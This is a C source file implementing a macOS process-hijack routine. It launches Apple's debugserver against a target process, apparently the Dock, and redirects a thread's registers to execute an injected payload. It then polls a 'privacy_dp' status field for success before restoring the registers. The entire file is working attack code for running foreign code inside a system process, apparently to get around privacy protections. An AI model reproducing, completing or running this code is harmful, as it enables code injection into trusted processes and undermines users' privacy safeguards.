#include "dock_hijack.h"
#include "rsp.h"

#include <CoreFoundation/CoreFoundation.h>
#include <Security/Security.h>
#include <fcntl.h>
#include <stddef.h>
#include <mach/mach.h>
#include <mach/mach_vm.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <unistd.h>

#define RSP_PORT 23485

#define DEBUGSERVER_XCODE_SUFFIX \
    "/../SharedFrameworks/LLDB.framework/Versions/A/Resources/debugserver"
#define DEBUGSERVER_CLT_SUFFIX \
    "/Library/PrivateFrameworks/LLDB.framework/Versions/A/Resources/debugserver"

#define XCODE_SELECT_LINK   "/var/db/xcode_select_link"
#define XCODE_DEVELOPER_DIR "/Applications/Xcode.app/Contents/Developer"
#define CLT_DEVELOPER_DIR   "/Library/Developer/CommandLineTools"

typedef struct {
    int num;
    uint64_t val;
} saved_reg_t;

#define DEBUGSERVER_REQUIREMENT "identifier \"com.apple.debugserver\" and anchor apple"

static int debugserver_is_trusted(const char *path)
{
    struct stat st;
    if (stat(path, &st) != 0 || !S_ISREG(st.st_mode) || access(path, X_OK) != 0)
        return 0;

    int trusted = 0;
    CFURLRef url = CFURLCreateFromFileSystemRepresentation(
        kCFAllocatorDefault, (const UInt8 *)path, (CFIndex)strlen(path), false);
    SecStaticCodeRef code = NULL;
    SecRequirementRef requirement = NULL;

    if (url &&
        SecStaticCodeCreateWithPath(url, kSecCSDefaultFlags, &code) == errSecSuccess &&
        SecRequirementCreateWithString(CFSTR(DEBUGSERVER_REQUIREMENT), kSecCSDefaultFlags, &requirement) == errSecSuccess &&
        SecStaticCodeCheckValidity(code, kSecCSStrictValidate, requirement) == errSecSuccess) {
        trusted = 1;
    }

    if (requirement) CFRelease(requirement);
    if (code) CFRelease(code);
    if (url) CFRelease(url);
    return trusted;
}

static int try_debugserver(char *path, size_t path_sz, const char *developer_dir, const char *suffix)
{
    int wrote = snprintf(path, path_sz, "%s%s", developer_dir, suffix);
    if (wrote < 0 || (size_t)wrote >= path_sz) return 0;
    return debugserver_is_trusted(path);
}

static int resolve_debugserver(char *path, size_t path_sz)
{
    const char *dirs[4];
    size_t dir_count = 0;

    char selected[1024];
    ssize_t len = readlink(XCODE_SELECT_LINK, selected, sizeof(selected) - 1);
    if (len > 0) {
        selected[len] = '\0';
        dirs[dir_count++] = selected;
    }
    dirs[dir_count++] = XCODE_DEVELOPER_DIR;
    dirs[dir_count++] = "/Applications/Xcode-27.2.0.app/Contents/Developer";
    dirs[dir_count++] = CLT_DEVELOPER_DIR;

    for (size_t i = 0; i < dir_count; i++) {
        if (try_debugserver(path, path_sz, dirs[i], DEBUGSERVER_XCODE_SUFFIX)) return 0;
        if (try_debugserver(path, path_sz, dirs[i], DEBUGSERVER_CLT_SUFFIX))   return 0;
    }

    return -1;
}

static pid_t spawn_debugserver(pid_t target)
{
    char ds_path[1024];
    char pid_arg[32], port_arg[32];
    if (resolve_debugserver(ds_path, sizeof(ds_path)) < 0) {
        fprintf(stderr, "could not locate an Apple-signed debugserver\n");
        return -1;
    }

    snprintf(pid_arg, sizeof(pid_arg), "--attach=%d", target);
    snprintf(port_arg, sizeof(port_arg), "localhost:%d", RSP_PORT);

    pid_t ds_pid = fork();
    if (ds_pid == 0) {
        int devnull = open("/dev/null", O_RDWR);
        if (devnull >= 0) {
            dup2(devnull, STDOUT_FILENO);
            dup2(devnull, STDERR_FILENO);
            close(devnull);
        }
        execl(ds_path, "debugserver", port_arg, pid_arg, NULL);
        _exit(127);
    }
    return ds_pid;
}

static void abort_threads(mach_port_t task)
{
    thread_act_array_t threads = NULL;
    mach_msg_type_number_t tcount = 0;
    if (task_threads(task, &threads, &tcount) != KERN_SUCCESS) return;
    for (mach_msg_type_number_t i = 0; i < tcount; i++) {
        thread_abort_safely(threads[i]);
        mach_port_deallocate(mach_task_self(), threads[i]);
    }
    vm_deallocate(mach_task_self(), (vm_address_t)threads, tcount * sizeof(thread_t));
}

static void parse_stop_thread(const char *reply, char *out, size_t outsz)
{
    const char *p = strstr(reply, "thread:");
    if (!p) return;
    p += 7;
    size_t i = 0;
    while (p[i] && p[i] != ';' && i < outsz - 1) {
        out[i] = p[i];
        i++;
    }
    out[i] = '\0';
}

int process_hijack_exec(pid_t pid, mach_port_t task,
                       mach_vm_address_t code, mach_vm_address_t spin_pc,
                       mach_vm_address_t stack_top, uint64_t x0)
{
    char rsp_buf[65536];
    saved_reg_t saved_regs[0x22];
    size_t saved_count = 0;
    int saved_regs_ok = 0;
    int ret = -1;
    char hijack_tid[32] = {0};

    pid_t ds_pid = spawn_debugserver(pid);
    if (ds_pid < 0) return -1;

    int sock = rsp_connect(RSP_PORT);
    if (sock < 0) {
        fprintf(stderr, "debugserver rsp connect failed\n");
        kill(ds_pid, SIGKILL);
        waitpid(ds_pid, NULL, 0);
        return -1;
    }

    usleep(200000);
    rsp_send(sock, "QStartNoAckMode");
    rsp_recv(sock, rsp_buf, sizeof(rsp_buf));

    rsp_send(sock, "?");
    char *reply = rsp_recv(sock, rsp_buf, sizeof(rsp_buf));
    if (!reply || reply[0] != 'T') {
        fprintf(stderr, "stop query failed\n");
        goto cleanup;
    }

    parse_stop_thread(reply, hijack_tid, sizeof(hijack_tid));

    if (hijack_tid[0]) {
        char cmd[40];
        snprintf(cmd, sizeof(cmd), "Hg%s", hijack_tid);
        rsp_send(sock, cmd);
        rsp_recv(sock, rsp_buf, sizeof(rsp_buf));
    }

    // abort_threads(task); — Do not abort threads in host process

    for (int reg = 0; reg <= 0x1f; reg++)
        saved_regs[saved_count++].num = reg;
    saved_regs[saved_count++].num = 0x21;
    saved_regs[saved_count++].num = 0x20;

    for (size_t i = 0; i < saved_count;) {
        if (rsp_get_reg(sock, saved_regs[i].num, &saved_regs[i].val,
                        rsp_buf, sizeof(rsp_buf)) == 0) {
            i++;
            continue;
        }
        if (saved_regs[i].num == 0x21) {
            saved_regs[i] = saved_regs[--saved_count];
            continue;
        }
        fprintf(stderr, "read reg %x failed\n", saved_regs[i].num);
        goto cleanup;
    }
    saved_regs_ok = 1;

    if (rsp_set_reg(sock, 0x00, x0,                 rsp_buf, sizeof(rsp_buf)) < 0 ||
        rsp_set_reg(sock, 0x20, (uint64_t)code,     rsp_buf, sizeof(rsp_buf)) < 0 ||
        rsp_set_reg(sock, 0x1e, (uint64_t)spin_pc,  rsp_buf, sizeof(rsp_buf)) < 0 ||
        rsp_set_reg(sock, 0x1f, (uint64_t)stack_top, rsp_buf, sizeof(rsp_buf)) < 0) {
        fprintf(stderr, "set pc/sp/x0/lr failed\n");
        goto cleanup;
    }

    rsp_send(sock, "c");

    // Poll dp->status
    {
        uint64_t status = 0;
        for (int i = 0; i < 80; i++) {
            usleep(50000);
            mach_vm_size_t outsz = 0;
            // status is at offset 16 of privacy_dp
            if (mach_vm_read_overwrite(task, x0 + 16,
                                       8, (mach_vm_address_t)&status, &outsz) == KERN_SUCCESS) {
                if (status != 0) {
                    fprintf(stderr, "dock_hijack: status progressed to 0x%llx\n", (unsigned long long)status);
                }
                if (status == 1) { ret = 0; break; }
                if (status == 2) {
                    fprintf(stderr, "dock_hijack: payload reported SA_ST_FAIL (2)\n");
                    break;
                }
            } else {
                fprintf(stderr, "dock_hijack: mach_vm_read_overwrite failed\n");
                break;
            }
        }
        if (ret != 0 && status == 0) {
            fprintf(stderr, "dock_hijack: status timed out at 0 (did blob_entry execute?)\n");
        }
    }

    // Stop and restore registers
    rsp_send(sock, "\x03");
    rsp_recv(sock, rsp_buf, sizeof(rsp_buf));

    if (hijack_tid[0]) {
        char cmd[40];
        snprintf(cmd, sizeof(cmd), "Hg%s", hijack_tid);
        rsp_send(sock, cmd);
        rsp_recv(sock, rsp_buf, sizeof(rsp_buf));
    }

    if (saved_regs_ok) {
        for (size_t i = 0; i < saved_count; i++) {
            if (rsp_set_reg(sock, saved_regs[i].num, saved_regs[i].val,
                            rsp_buf, sizeof(rsp_buf)) < 0) {
                fprintf(stderr, "restore reg %x failed\n", saved_regs[i].num);
                ret = -1;
                break;
            }
        }
    }

    rsp_send(sock, "D");
    rsp_recv(sock, rsp_buf, sizeof(rsp_buf));

cleanup:
    close(sock);
    kill(ds_pid, SIGKILL);
    waitpid(ds_pid, NULL, 0);
    return ret;
}
